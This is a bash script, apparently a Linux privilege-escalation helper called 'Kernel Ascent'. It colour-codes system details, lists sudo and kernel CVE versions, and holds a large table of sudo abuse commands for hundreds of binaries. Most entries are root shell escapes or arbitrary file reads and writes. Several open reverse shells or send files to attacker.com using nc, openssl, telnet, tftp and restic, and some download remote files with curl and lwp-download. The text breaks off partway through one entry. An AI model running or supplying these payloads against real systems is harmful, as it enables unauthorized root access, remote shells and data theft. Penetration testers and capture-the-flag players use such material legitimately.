#!/bin/bash

# ---------------------------
# Color codes
# ---------------------------
ESC="\033["
RESET="${ESC}0m"
RED="${ESC}31m"
GREEN="${ESC}32m"
YELLOW="${ESC}33m"
BLUE="${ESC}34m"
PURPLE="${ESC}35m"
RED_ON_YELLOW="${ESC}31;43m"

# Utility: choose color based on label (heuristics)
get_color_for_label() {
  local label="$1"
  label_lower="$(echo "$label" | tr '[:upper:]' '[:lower:]')"

  # Highest severity (fix ASAP) == red on yellow
  if [[ "$label_lower" =~ sudo ]] ||
     [[ "$label_lower" =~ "kernel version" ]] ||
     [[ "$label_lower" =~ "uid" && "$label_lower" =~ "0" ]]; then
    printf "%s" "$RED_ON_YELLOW"
    return
  fi

  # Potentially exploitable == red only
  if [[ "$label_lower" =~ bash ]] ||
     [[ "$label_lower" =~ "suid" ]] ||
     [[ "$label_lower" =~ "setuid" ]] ||
     [[ "$label_lower" =~ "sensitive" ]] ||
     [[ "$label_lower" =~ "path variable" ]] ||
     [[ "$label_lower" =~ "environment variables" ]]; then
    printf "%s" "$RED"
    return
  fi

  # Suspicious / unclear == yellow
  if [[ "$label_lower" =~ ip ]] ||
     [[ "$label_lower" =~ uptime ]] ||
     [[ "$label_lower" =~ "disk usage" ]] ||
     [[ "$label_lower" =~ memory ]] ||
     [[ "$label_lower" =~ domain ]] ||
     [[ "$label_lower" =~ "last boot" ]]; then
    printf "%s" "$YELLOW"
    return
  fi

  #  Purple for buzzwords (Username, Hostname, /etc, HOME, PWD)
  if [[ "$label_lower" =~ user ]] ||
     [[ "$label_lower" =~ username ]] ||
     [[ "$label_lower" =~ hostname ]] ||
     [[ "$label_lower" =~ "/etc" ]] ||
     [[ "$label_lower" =~ home ]] ||
     [[ "$label_lower" =~ pwd ]] ||
     [[ "$label_lower" =~ hostname ]] ||
     [[ "$label_lower" =~ "fully qualified" ]]; then
    printf "%s" "$PURPLE"
    return
  fi

  # Blue for generic unique info
  if [[ "$label_lower" =~ ip ]] ||
     [[ "$label_lower" =~ domain ]] ||
     [[ "$label_lower" =~ "fully qualified" ]] ||
     [[ "$label_lower" =~ "addresses" ]]; then
    printf "%s" "$BLUE"
    return
  fi

  # Default Safe == Green
  printf "%s" "$GREEN"
}

# Utility to print a label and value pair with chosen colors
colored_kv() {
  local label="$1"
  local value="$2"
  local label_color
  label_color="$(get_color_for_label "$label")"
  if [[ "$label" =~ Sudo ]] || [[ "$label" =~ "Kernel Version" ]] || [[ "$label" =~ "UID" ]]; then
    printf "%b%-28s%b %b%s%b\n" "$PURPLE" "$label" "$RESET" "$RED_ON_YELLOW" "$value" "$RESET"
    return
  fi

  if [[ "$label" =~ User ]] || [[ "$label" =~ Hostname ]] || [[ "$label" =~ PWD ]] || [[ "$label" =~ HOME ]] || [[ "$label" =~ /etc ]]; then
    printf "%b%-28s%b %b%s%b\n" "$PURPLE" "$label" "$RESET" "$PURPLE" "$value" "$RESET"
    return
  fi

  if echo "$value" | grep -qi "root"; then
    printf "%b%-28s%b %b%s%b\n" "$label_color" "$label" "$RESET" "$RED" "$value" "$RESET"
    return
  fi

  if echo "$value" | grep -Eq '([0-9]{1,3}\.){3}[0-9]{1,3}'; then
    printf "%b%-28s%b %b%s%b\n" "$label_color" "$label" "$RESET" "$BLUE" "$value" "$RESET"
    return
  fi

  printf "%b%-28s%b %b%s%b\n" "$label_color" "$label" "$RESET" "$GREEN" "$value" "$RESET"
}

# ---------------------------
# Printing the Title Banner for the Project
# ---------------------------
print_title_banner() {
	echo "+===================================================================================+"
	echo "|+---------------------------------------------------------------------------------+|"
	echo "||   _  _______ ____  _   _ _____ _          _    ____   ____ _____ _   _ _____    ||"
	echo "||  | |/ / ____|  _ \| \ | | ____| |        / \  / ___| / ___| ____| \ | |_   _|   ||"
	echo "||  | ' /|  _| | |_) |  \| |  _| | |       / _ \ \___ \| |   |  _| |  \| | | |     ||"
	echo "||  | . \| |___|  _ <| |\  | |___| |___   / ___ \ ___) | |___| |___| |\  | | |     ||"
	echo "||  |_|\_\_____|_| \_\_| \_|_____|_____| /_/   \_\____/ \____|_____|_| \_| |_|     ||"
	echo "||                                                                                 ||"
	echo "|+---------------------------------------------------------------------------------+|"
	echo "|+---------------------------------------------------------------------------------+|"
	echo "||               Kernel Ascent - Ascend to Root, descend to Boot.                  ||"
	echo "|+---------------------------------------------------------------------------------+|"
	echo "+===================================================================================+"
}

# ---------------------------
# Declaring some Very Important Variables
# ---------------------------
declare -a SUDO_VERSIONS_CVE=("CVE-2025-32463:1.9.14" "CVE-2025-32463:1.9.14p1" "CVE-2025-32463:1.9.14p2" "CVE-2025-32463:1.9.15" "CVE-2025-32463:1.9.15p1" "CVE-2025-32463:1.9.15p2" "CVE-2025-32463:1.9.10")
declare -a KERNEL_VERSIONS_CVE=("CVE-2024-26686:3.2" "CVE-2022-3649:3.2" "CVE-2024-26687:3.2" "CVE-2022-3646:3.2" "CVE-2022-0001:3.2" "CVE-2022-0002:3.2" "CVE-2023-52615:3.2" "CVE-2023-52614:3.2" "CVE-2023-52617:3.2" "CVE-2023-52619:3.2" "CVE-2023-52618:3.2")
declare -a CAPABILITIES=("aria2c" "arp" "as" "base64" "bash" "busybox" "capsh" "chmod" "chown" "cp" "curl" "dash" "date" "dd" "dmsetup" "docker")
declare -a SGID_BINARY=("aria2c" "arp" "as" "base64" "bash" "busybox" "capsh" "chmod" "chown" "cp" "curl" "dash" "date" "dd" "dmsetup" "docker")
declare -a SUDO_BINARIES=("apt" "sudo" "apt-get" "aria2c" "arp" "as" "ash" "at" "awk" "base64" "bash" "bpftrace" "bridge" "busybox" "bzip2" "capsh")
declare -a SUID_BINARIES=("ab" "agetty" "apt" "apt-get" "ar" "aria2c" "arp" "as" "ash" "at" "awk" "base64" "bash" "bc" "bpftrace" "bridge" "busybox")
declare -A SUDO_EXPLOITS=(['vigr']='sudo vigr' ['msguniq']='LFILE=file_to_read\nsudo msguniq -P $LFILE\n' ['scp']='TF=$(mktemp)\necho '\''sh 0<&2 1>&2'\'' > $TF\nchmod +x "$TF"\nsudo scp -S $TF x y:\n' ['dstat']='echo '\''import os; os.execv("/bin/sh", ["sh"])'\'' >/usr/local/share/dstat/dstat_xxx.py\nsudo dstat --xxx' ['tasksh']='sudo tasksh\n!/bin/sh' ['gdb']='sudo gdb -nx -ex '\''!sh'\'' -ex quit' ['ssh']='sudo ssh -o ProxyCommand='\'';sh 0<&2 1>&2'\'' x' ['pdftex']='sudo pdftex --shell-escape '\''\write18{/bin/sh}\end'\''\n' ['ip']='LFILE=file_to_read\nsudo ip -force -batch "$LFILE"\n\n\nsudo ip netns add foo\nsudo ip netns exec foo /bin/sh\nsudo ip netns delete foo\n\n\nsudo ip netns add foo\nsudo ip netns exec foo /bin/ln -s /proc/1/ns/net /var/run/netns/bar\nsudo ip netns exec bar /bin/sh\nsudo ip netns delete foo\nsudo ip netns delete bar' ['dig']='LFILE=file_to_read\nsudo dig -f $LFILE\n' ['pry']='sudo pry\nsystem("/bin/sh")\n' ['c89']='sudo c89 -wrapper /bin/sh,-s .' ['python']='sudo python -c '\''import os; os.system("/bin/sh")'\''' ['nohup']='sudo nohup /bin/sh -c "sh <$(tty) >$(tty) 2>$(tty)"' ['ld.so']='sudo /lib/ld.so /bin/sh' ['ssh-keygen']='sudo ssh-keygen -D ./lib.so' ['bridge']='LFILE=file_to_read\nsudo bridge -b "$LFILE"' ['rsync']='sudo rsync -e '\''sh -c "sh 0<&2 1>&2"'\'' 127.0.0.1:/dev/null' ['xdg-user-dir']='sudo xdg-user-dir '\''}; /bin/sh #'\''' ['pip']='TF=$(mktemp -d)\necho "import os; os.execl('\''/bin/sh'\'', '\''sh'\'', '\''-c'\'', '\''sh <$(tty) >$(tty) 2>$(tty)'\'')" > $TF/setup.py\nsudo pip install $TF' ['apache2ctl']='LFILE=file_to_read\nsudo apache2ctl -c "Include $LFILE" -k stop' ['paste']='LFILE=file_to_read\nsudo paste $LFILE' ['pkg']='sudo pkg install -y --no-repo-update ./x-1.0.txz' ['tbl']='LFILE=file_to_read\nsudo tbl $LFILE' ['pkexec']='sudo pkexec /bin/sh' ['check_memory']='LFILE=file_to_read\nsudo check_memory --extra-opts=@$LFILE' ['joe']='sudo joe\n^K!/bin/sh' ['aws']='sudo aws help\n!/bin/sh' ['more']='TERM= sudo more /etc/profile\n!/bin/sh' ['busctl']='sudo busctl set-property org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager LogLevel s debug --address=unixexec:path=/bin/sh,argv1=-c,argv2='\''/bin/sh -i 0<&2 1>&2'\''\n' ['check_statusfile']='LFILE=file_to_read\nsudo check_statusfile $LFILE' ['kubectl']='LFILE=dir_to_serve\nsudo kubectl proxy --address=0.0.0.0 --port=4444 --www=$LFILE --www-prefix=/x/' ['restic']='RHOST=attacker.com\nRPORT=12345\nLFILE=file_or_dir_to_get\nNAME=backup_name\nsudo restic backup -r "rest:http://$RHOST:$RPORT/$NAME" "$LFILE"\n' ['mawk']='sudo mawk '\''BEGIN {system("/bin/sh")}'\''' ['minicom']='sudo minicom -D /dev/null\n' ['ln']='sudo ln -fs /bin/sh /bin/ln\nsudo ln' ['lwp-request']='LFILE=file_to_read\nsudo lwp-request "file://$LFILE"' ['aoss']='sudo aoss /bin/sh' ['less']='sudo less /etc/profile\n!/bin/sh\n' ['irb']='sudo irb\nexec '\''/bin/bash'\''' ['posh']='sudo posh' ['look']='LFILE=file_to_read\nsudo look '\'''\'' "$LFILE"' ['msfconsole']='sudo msfconsole\nmsf6 > irb\n>> system("/bin/sh")' ['chroot']='sudo chroot /' ['ssh-keyscan']='LFILE=file_to_read\nsudo ssh-keyscan -f $LFILE' ['zypper']='sudo zypper x\n\n\nTF=$(mktemp -d)\ncp /bin/sh $TF/zypper-x\nsudo PATH=$TF:$PATH zypper x' ['ss']='LFILE=file_to_read\nsudo ss -a -F $LFILE' ['certbot']='TF=$(mktemp -d)\nsudo certbot certonly -n -d x --standalone --dry-run --agree-tos --email x --logs-dir $TF --work-dir $TF --config-dir $TF --pre-hook '\''/bin/sh 1>&0 2>&0'\''' ['sftp']='HOST=user@attacker.com\nsudo sftp $HOST\n!/bin/sh' ['screen']='sudo screen' ['ksshell']='LFILE=file_to_read\nsudo ksshell -i $LFILE' ['su']='sudo su' ['mysql']='sudo mysql -e '\''\! /bin/sh'\''' ['facter']='TF=$(mktemp -d)\necho '\''exec("/bin/sh")'\'' > $TF/x.rb\nsudo FACTERLIB=$TF facter' ['iconv']='LFILE=file_to_read\n./iconv -f 8859_1 -t 8859_1 "$LFILE"' ['nl']='LFILE=file_to_read\nsudo nl -bn -w1 -s '\'''\'' $LFILE' ['apt']='sudo apt changelog apt\n!/bin/sh\n\n\nTF=$(mktemp)\necho '\''Dpkg::Pre-Invoke {"/bin/sh;false"}'\'' > $TF\nsudo apt install -c $TF sl\n\n\nsudo apt update -o APT::Update::Pre-Invoke::=/bin/sh' ['top']='echo -e '\''pipe\tx\texec /bin/sh 1>&0 2>&0'\'' >>/root/.config/procps/toprc\nsudo top\n# press return twice\nreset' ['cupsfilter']='LFILE=file_to_read\nsudo cupsfilter -i application/octet-stream -m application/octet-stream $LFILE\n' ['head']='LFILE=file_to_read\nsudo head -c1G "$LFILE"' ['xxd']='LFILE=file_to_read\nsudo xxd "$LFILE" | xxd -r' ['mount']='sudo mount -o bind /bin/sh /bin/mount\nsudo mount' ['jtag']='sudo jtag --interactive\nshell /bin/sh' ['ksu']='sudo ksu -q -e /bin/sh' ['sed']='sudo sed -n '\''1e exec sh 1>&0'\'' /etc/hosts' ['ispell']='sudo ispell /etc/passwd\n!/bin/sh' ['lftp']='sudo lftp -c '\''!/bin/sh'\''' ['jrunscript']='sudo jrunscript -e "exec('\''/bin/sh -c \$@|sh _ echo sh <$(tty) >$(tty) 2>$(tty)'\'')"' ['valgrind']='sudo valgrind /bin/sh' ['openvpn']='sudo openvpn --dev null --script-security 2 --up '\''/bin/sh -c sh'\''\n\n\nLFILE=file_to_read\nsudo openvpn --config "$LFILE"' ['setarch']='sudo setarch $(arch) /bin/sh' ['xargs']='sudo xargs -a /dev/null sh' ['bzip2']='LFILE=file_to_read\nsudo bzip2 -c $LFILE | bzip2 -d' ['npm']='TF=$(mktemp -d)\necho '\''{"scripts": {"preinstall": "/bin/sh"}}'\'' > $TF/package.json\nsudo npm -C $TF --unsafe-perm i' ['msgmerge']='LFILE=file_to_read\nsudo msgmerge -P $LFILE /dev/null\n' ['nsenter']='sudo nsenter /bin/sh' ['start-stop-daemon']='sudo start-stop-daemon -n $RANDOM -S -x /bin/sh' ['tclsh']='sudo tclsh\nexec /bin/sh <@stdin >@stdout 2>@stderr' ['as']='LFILE=file_to_read\nsudo as @$LFILE' ['perl']='sudo perl -e '\''exec "/bin/sh";'\''' ['task']='sudo task execute /bin/sh' ['yash']='sudo yash' ['debugfs']='sudo debugfs\n!/bin/sh' ['tic']='LFILE=file_to_read\nsudo tic -C "$LFILE"' ['aria2c']='COMMAND='\''id'\''\nTF=$(mktemp)\necho "$COMMAND" > $TF\nchmod +x $TF\nsudo aria2c --on-download-error=$TF http://x\n' ['cdist']='sudo cdist shell -s /bin/sh' ['base64']='LFILE=file_to_read\nsudo base64 "$LFILE" | base64 --decode' ['efax']='LFILE=file_to_read\nsudo efax -d "$LFILE"' ['torsocks']='sudo torsocks /bin/sh' ['tmate']='sudo tmate -c /bin/sh' ['zsoelim']='LFILE=file_to_read\nsudo zsoelim "$LFILE"' ['vim']='sudo vim -c '\'':!/bin/sh'\''\n\nsudo vim -c '\'':py import os; os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''\n\nsudo vim -c '\'':lua os.execute("reset; exec sh")'\''' ['rvim']='sudo rvim -c '\'':py import os; os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''\n\nsudo rvim -c '\'':lua os.execute("reset; exec sh")'\''' ['cobc']='TF=$(mktemp -d)\necho '\''CALL "SYSTEM" USING "/bin/sh".'\'' > $TF/x\nsudo cobc -xFj --frelax-syntax-checks $TF/x' ['ncdu']='sudo ncdu\nb\n' ['loginctl']='sudo loginctl user-status\n!/bin/sh' ['ar']='TF=$(mktemp -u)\nLFILE=file_to_read\nsudo ar r "$TF" "$LFILE"\ncat "$TF"' ['fold']='LFILE=file_to_read\nsudo fold -w99999999 "$LFILE"' ['puppet']='sudo puppet apply -e "exec { '\''/bin/sh -c \"exec sh -i <$(tty) >$(tty) 2>$(tty)\"'\'': }"' ['awk']='sudo awk '\''BEGIN {system("/bin/sh")}'\''' ['node']='sudo node -e '\''require("child_process").spawn("/bin/sh", {stdio: [0, 1, 2]})'\''\n' ['find']='sudo find . -exec /bin/sh \; -quit' ['ntpdate']='LFILE=file_to_read\nsudo ntpdate -a x -k $LFILE -d localhost\n' ['sg']='sudo sg root' ['batcat']='sudo batcat --paging always /etc/profile\n!/bin/sh' ['enscript']='sudo enscript /dev/null -qo /dev/null -I '\''/bin/sh >&2'\''' ['bpftrace']='sudo bpftrace -e '\''BEGIN {system("/bin/sh");exit()}'\''\n\nTF=$(mktemp)\necho '\''BEGIN {system("/bin/sh");exit()}'\'' >$TF\nsudo bpftrace $TF\n\n\nsudo bpftrace -c /bin/sh -e '\''END {exit()}'\''' ['w3m']='LFILE=file_to_read\nsudo w3m "$LFILE" -dump' ['exiftool']='LFILE=file_to_write\nINPUT=input_file\nsudo exiftool -filename=$LFILE $INPUT' ['dmesg']='sudo dmesg -H\n!/bin/sh' ['base32']='LFILE=file_to_read\nsudo base32 "$LFILE" | base32 --decode' ['dnf']='sudo dnf install -y x-1.0-1.noarch.rpm' ['zsh']='sudo zsh' ['openvt']='COMMAND=id\nTF=$(mktemp -u)\nsudo openvt -- sh -c "$COMMAND >$TF 2>&1"\ncat $TF' ['basez']='LFILE=file_to_read\nsudo basez "$LFILE" | basez --decode' ['unzip']='sudo unzip -K shell.zip\n./sh -p\n' ['fmt']='LFILE=file_to_read\nsudo fmt -999 "$LFILE"' ['run-mailcap']='sudo run-mailcap --action=view /etc/hosts\n!/bin/sh' ['pexec']='sudo pexec /bin/sh' ['rake']='sudo rake -p '\''`/bin/sh 1>&0`'\''' ['gzip']='LFILE=file_to_read\nsudo gzip -f $LFILE -t' ['chmod']='LFILE=file_to_change\nsudo chmod 6777 $LFILE' ['env']='sudo env /bin/sh' ['readelf']='LFILE=file_to_read\nsudo readelf -a @$LFILE' ['diff']='LFILE=file_to_read\nsudo diff --line-format=%L /dev/null $LFILE' ['timedatectl']='sudo timedatectl list-timezones\n!/bin/sh' ['dd']='LFILE=file_to_write\necho "data" | sudo dd of=$LFILE' ['ed']='sudo ed\n!/bin/sh\n' ['pic']='sudo pic -U\n.PS\nsh X sh X\n' ['msgconv']='LFILE=file_to_read\nsudo msgconv -P $LFILE\n' ['nft']='LFILE=file_to_read\nsudo nft -f "$LFILE"' ['highlight']='LFILE=file_to_read\nsudo highlight --no-doc --failsafe "$LFILE"' ['lualatex']='sudo lualatex -shell-escape '\''\documentclass{article}\begin{document}\directlua{os.execute("/bin/sh")}\end{document}'\''' ['latexmk']='sudo latexmk -e '\''exec "/bin/sh";'\''' ['mtr']='LFILE=file_to_read\nsudo mtr --raw -F "$LFILE"' ['comm']='LFILE=file_to_read\nsudo comm $LFILE /dev/null 2>/dev/null' ['luatex']='sudo luatex -shell-escape '\''\directlua{os.execute("/bin/sh")}\end'\''' ['dmidecode']='LFILE=file_to_write\nsudo dmidecode --no-sysfs -d x.dmi --dump-bin "$LFILE"' ['gem']='sudo gem open -e "/bin/sh -c /bin/sh" rdoc' ['c99']='sudo c99 -wrapper /bin/sh,-s .' ['genisoimage']='LFILE=file_to_read\nsudo genisoimage -q -o - "$LFILE"' ['dvips']='tex '\''\special{psfile="`/bin/sh 1>&0"}\end'\''\nsudo dvips -R0 texput.dvi\n' ['sqlmap']='sudo sqlmap -u 127.0.0.1 --eval="import os; os.system('\''/bin/sh'\'')"' ['lua']='sudo lua -e '\''os.execute("/bin/sh")'\''' ['lwp-download']='URL=http://attacker.com/file_to_get\nLFILE=file_to_save\nsudo lwp-download $URL $LFILE\n' ['check_by_ssh']='sudo check_by_ssh -o "ProxyCommand /bin/sh -i <$(tty) |& tee $(tty)" -H localhost -C xx' ['scrot']='sudo scrot -e /bin/sh' ['systemd-resolve']='sudo systemd-resolve --status\n!sh' ['aspell']='LFILE=file_to_read\nsudo aspell -c "$LFILE"' ['cut']='LFILE=file_to_read\nsudo cut -d "" -f1 "$LFILE"' ['rview']='sudo rview -c '\'':py import os; os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''\n\nsudo rview -c '\'':lua os.execute("reset; exec sh")'\''' ['perlbug']='sudo perlbug -s '\''x x x'\'' -r x -c x -e '\''exec /bin/sh;'\''' ['unshare']='sudo unshare /bin/sh' ['bconsole']='sudo bconsole\n@exec /bin/sh\n' ['pidstat']='COMMAND=id\nsudo pidstat -e $COMMAND\n' ['gcore']='sudo gcore $PID' ['knife']='sudo knife exec -E '\''exec "/bin/sh"'\''' ['openssl']='RHOST=attacker.com\nRPORT=12345\nmkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | sudo openssl s_client -quiet -connect $RHOST:$RPORT > /tmp/s; rm /tmp/s\n' ['fish']='sudo fish' ['telnet']='RHOST=attacker.com\nRPORT=12345\nsudo telnet $RHOST $RPORT\n^]\n!/bin/sh\n' ['dosbox']='LFILE='\''\path\to\file_to_write'\''\nsudo dosbox -c '\''mount c /'\'' -c "echo DATA >c:$LFILE" -c exit' ['atobm']='LFILE=file_to_read\nsudo atobm $LFILE 2>&1 | awk -F "'\''" '\''{printf "%s", $2}'\''\n' ['pwsh']='sudo pwsh' ['base58']='LFILE=file_to_read\nsudo base58 "$LFILE" | base58 --decode' ['clamscan']='LFILE=file_to_read\nTF=$(mktemp -d)\ntouch $TF/empty.yara\nsudo clamscan --no-summary -d $TF -f $LFILE 2>&1 | sed -nE '\''s/^(.*): No such file or directory$/\1/p'\''' ['tftp']='RHOST=attacker.com\nsudo tftp $RHOST\nput file_to_send' ['ksh']='sudo ksh' ['ftp']='sudo ftp\n!/bin/sh' ['ionice']='sudo ionice /bin/sh' ['od']='LFILE=file_to_read\nsudo od -An -c -w9999 "$LFILE"' ['softlimit']='sudo softlimit /bin/sh' ['cp']='LFILE=file_to_write\necho "DATA" | sudo cp /dev/stdin "$LFILE"\n\n\nLFILE=file_to_write\nTF=$(mktemp)\necho "DATA" > $TF\nsudo cp $TF $LFILE\n\n\nsudo cp /bin/sh /bin/cp\nsudo cp' ['emacs']='sudo emacs -Q -nw --eval '\''(term "/bin/sh")'\''' ['cpan']='sudo cpan\n! exec '\''/bin/bash'\''' ['capsh']='sudo capsh --' ['vagrant']='cd $(mktemp -d)\necho '\''exec "/bin/sh"'\'' > Vagrantfile\nvagrant up\n' ['rpmquery']='sudo rpmquery --eval '\''%{lua:posix.exec("/bin/sh")}'\''' ['hping3']='sudo hping3\n/bin/sh\n\n\nRHOST=attacker.com\nLFILE=file_to_read\nsudo hping3 "$RHOST" --icmp --data 500 --sign xxx --file "$LFILE"' ['gimp']='sudo gimp -idf --batch-interpreter=python-fu-eval -b '\''import os; os.system("sh")'\''' ['tmux']='sudo tmux' ['gawk']='sudo gawk '\''BEGIN {system("/bin/sh")}'\''' ['xetex']='sudo xetex --shell-escape '\''\write18{/bin/sh}\end'\''\n' ['bash']='sudo bash' ['composer']='TF=$(mktemp -d)\necho '\''{"scripts":{"x":"/bin/sh -i 0<&3 1>&3 2>&3"}}'\'' >$TF/composer.json\nsudo composer --working-dir=$TF run-script x' ['pdflatex']='sudo pdflatex '\''\documentclass{article}\usepackage{verbatim}\begin{document}\verbatiminput{file_to_read}\end{document}'\''\npdftotext article.pdf -\n\n\nsudo pdflatex --shell-escape '\''\documentclass{article}\begin{document}\immediate\write18{/bin/sh}\end{document}'\''\n' ['ghci']='sudo ghci\nSystem.Process.callCommand "/bin/sh"' ['wget']='TF=$(mktemp)\nchmod +x $TF\necho -e '\''#!/bin/sh\n/bin/sh 1>&0'\'' >$TF\nsudo wget --use-askpass=$TF 0' ['arp']='LFILE=file_to_read\nsudo arp -v -f "$LFILE"' ['systemctl']='TF=$(mktemp)\necho /bin/sh >$TF\nchmod +x $TF\nsudo SYSTEMD_EDITOR=$TF systemctl edit system.slice\n\n\nTF=$(mktemp).service\necho '\''[Service]\nType=oneshot\nExecStart=/bin/sh -c "id > /tmp/output"\n[Install]\nWantedBy=multi-user.target'\'' > $TF\nsudo systemctl link $TF\nsudo systemctl enable --now $TF\n\n\nsudo systemctl\n!sh' ['terraform']='sudo terraform console\nfile("file_to_read")\n' ['rc']='sudo rc -c '\''/bin/sh'\''' ['socat']='sudo socat stdin exec:/bin/sh\n' ['busybox']='sudo busybox sh' ['vi']='sudo vi -c '\'':!/bin/sh'\'' /dev/null' ['logsave']='sudo logsave /dev/null /bin/sh -i' ['jjs']='echo "Java.type('\''java.lang.Runtime'\'').getRuntime().exec('\''/bin/sh -c \$@|sh _ echo sh <$(tty) >$(tty) 2>$(tty)'\'').waitFor()" | sudo jjs' ['pdb']='TF=$(mktemp)\necho '\''import os; os.system("/bin/sh")'\'' > $TF\nsudo pdb $TF\ncont' ['shuf']='LFILE=file_to_write\nsudo shuf -e DATA -o "$LFILE"' ['sash']='sudo sash' ['msgfilter']='echo x | sudo msgfilter -P /bin/sh -c '\''/bin/sh 0<&2 1>&2; kill $PPID'\''\n' ['rpm']='sudo rpm --eval '\''%{lua:os.execute("/bin/sh")}'\''\n\nsudo rpm -ivh x-1.0-1.noarch.rpm' ['cpio']='echo '\''/bin/sh </dev/tty >/dev/tty'\'' >localhost\nsudo cpio -o --rsh-command /bin/sh -F localhost:\n\n\nLFILE=file_to_read\nTF=$(mktemp -d)\necho "$LFILE" | sudo cpio -R $UID -dp $TF\ncat "$TF/$LFILE"\n\n\nLFILE=file_to_write\nLDIR=where_to_write\necho DATA >$LFILE\necho $LFILE | sudo cpio -R 0:0 -p $LDIR' ['script']='sudo script -q /dev/null' ['eqn']='LFILE=file_to_read\nsudo eqn "$LFILE"' ['flock']='sudo flock -u / /bin/sh' ['tac']='LFILE=file_to_read\nsudo tac -s '\''RANDOM'\'' "$LFILE"' ['runscript']='TF=$(mktemp)\necho '\''! exec /bin/sh'\'' >$TF\nsudo runscript $TF' ['taskset']='sudo taskset 1 /bin/sh' ['rlwrap']='sudo rlwrap /bin/sh' ['easy_install']='TF=$(mktemp -d)\necho "import os; os.execl('\''/bin/sh'\'', '\''sh'\'', '\''-c'\'', '\''sh <$(tty) >$(tty) 2>$(tty)'\'')" > $TF/setup.py\nsudo easy_install $TF' ['msgattrib']='LFILE=file_to_read\nsudo msgattrib -P $LFILE\n' ['ruby']='sudo ruby -e '\''exec "/bin/sh"'\''' ['expand']='LFILE=file_to_read\nsudo expand "$LFILE"' ['xpad']='LFILE=file_to_read\nsudo xpad -f "$LFILE"' ['basenc']='LFILE=file_to_read\nsudo basenc --base64 $LFILE | basenc -d --base64' ['curl']='URL=http://attacker.com/file_to_get\nLFILE=file_to_save\nsudo curl $URL -o $LFILE' ['whiptail']='LFILE=file_to_read\nsudo whiptail --textbox --scrolltext "$LFILE" 0 0' ['wc']='LFILE=file_to_read\nsudo wc --files0-from "$LFILE"' ['snap']='sudo snap install xxxx_1.0_all.snap --dangerous --devmode' ['gcc']='sudo gcc -wrapper /bin/sh,-s .' ['nano']='sudo nano\n^R^X\nreset; sh 1>&0 2>&0' ['gtester']='TF=$(mktemp)\necho '\''#!/bin/sh'\'' > $TF\necho '\''exec /bin/sh 0<&1'\'' >> $TF\nchmod +x $TF\nsudo gtester -q $TF\n' ['perf']='sudo perf stat /bin/sh' ['nc']='RHOST=attacker.com\nRPORT=12345\nsudo nc -e /bin/sh $RHOST $RPORT\n' ['cowthink']='TF=$(mktemp)\necho '\''exec "/bin/sh";'\'' >$TF\nsudo cowthink -f $TF x' ['expect']='sudo expect -c '\''spawn /bin/sh;interact'\''' ['time']='sudo /usr/bin/time /bin/sh' ['file']='LFILE=file_to_read\nsudo file -f $LFILE' ['smbclient']='sudo smbclient '\''\\attacker\share'\''\n!/bin/sh' ['grep']='LFILE=file_to_read\nsudo grep '\'''\'' $LFILE' ['ex']='sudo ex\n!/bin/sh' ['pico']='sudo pico\n^R^X\nreset; sh 1>&0 2>&0' ['xelatex']='sudo xelatex '\''\documentclass{article}\usepackage{verbatim}\begin{document}\verbatiminput{file_to_read}\end{document}'\''\nstrings article.dvi\n\n\nsudo xelatex --shell-escape '\''\documentclass{article}\begin{document}\immediate\write18{/bin/sh}\end{document}'\''\n' ['split']='sudo split --filter=/bin/sh /dev/stdin' ['yarn']='sudo yarn exec /bin/sh' ['join']='LFILE=file_to_read\nsudo join -a 2 /dev/null $LFILE' ['nasm']='LFILE=file_to_read\nsudo nasm -@ $LFILE' ['setfacl']='LFILE=file_to_change\nUSER=somebody\nsudo setfacl -m -u:$USER:rwx $LFILE' ['csvtool']='sudo csvtool call '\''/bin/sh;false'\'' /etc/passwd' ['ssh-agent']='sudo ssh-agent /bin/' ['docker']='sudo docker run -v /:/mnt --rm -it alpine chroot /mnt sh' ['yum']='sudo yum localinstall -y x-1.0-1.noarch.rpm\n\n\nTF=$(mktemp -d)\ncat >$TF/x<<EOF\n[main]\nplugins=1\npluginpath=$TF\npluginconfpath=$TF\nEOF\n\ncat >$TF/y.conf<<EOF\n[main]\nenabled=1\nEOF\n\ncat >$TF/y.py<<EOF\nimport os\nimport yum\nfrom yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE\nrequires_api_version='\''2.1'\''\ndef init_hook(conduit):\n  os.execl('\''/bin/sh'\'','\''/bin/sh'\'')\nEOF\n\nsudo yum -c $TF/x --enableplugin=y' ['strings']='LFILE=file_to_read\nsudo strings "$LFILE"' ['update-alternatives']='LFILE=/path/to/file_to_write\nTF=$(mktemp)\necho DATA >$TF\nsudo update-alternatives --force --install "$LFILE" x "$TF" 0\n' ['wall']='LFILE=file_to_read\nsudo wall --nobanner "$LFILE"' ['at']='echo "/bin/sh <$(tty) >$(tty) 2>$(tty)" | sudo at now; tail -f /dev/null' ['check_cups']='LFILE=file_to_read\nsudo check_cups --extra-opts=@$LFILE' ['varnishncsa']='LFILE=file_to_write\nsudo varnishncsa -g request -q '\''ReqURL ~ "/xxx"'\'' -F '\''%{yyy}i'\'' -w "$LFILE"\n' ['nawk']='sudo nawk '\''BEGIN {system("/bin/sh")}'\''' ['date']='LFILE=file_to_read\nsudo date -f $LFILE' ['cpulimit']='sudo cpulimit -l 100 -f /bin/sh' ['wish']='sudo wish\nexec /bin/sh <@stdin >@stdout 2>@stderr' ['grc']='sudo grc --pty /bin/sh' ['tcpdump']='COMMAND='\''id'\''\nTF=$(mktemp)\necho "$COMMAND" > $TF\nchmod +x $TF\nsudo tcpdump -ln -i lo -w /dev/null -W 1 -G 1 -z $TF -Z root' ['ul']='LFILE=file_to_read\nsudo ul "$LFILE"' ['xz']='LFILE=file_to_read\nsudo xz -c "$LFILE" | xz -d' ['uniq']='LFILE=file_to_read\nsudo uniq "$LFILE"' ['vimdiff']='sudo vimdiff -c '\'':!/bin/sh'\''\n\nsudo vimdiff -c '\'':py import os; os.execl("/bin/sh", "sh", "-c", "reset; exec sh")'\''\n\nsudo vimdiff -c '\'':lua os.execute("reset; exec sh")'\''' ['virsh']='SCRIPT=script_to_run\nTF=$(mktemp)\ncat > $TF << EOF\n<domain type='\''kvm'\''>\n  <name>x</name>\n  <os>\n    <type arch='\''x86_64'\''>hvm</type>\n  </os>\n  <memory unit='\''KiB'\''>1</memory>\n  <devices>\n    <interface type='\''ethernet'\''>\n      <script path='\''$SCRIPT'\''/>\n    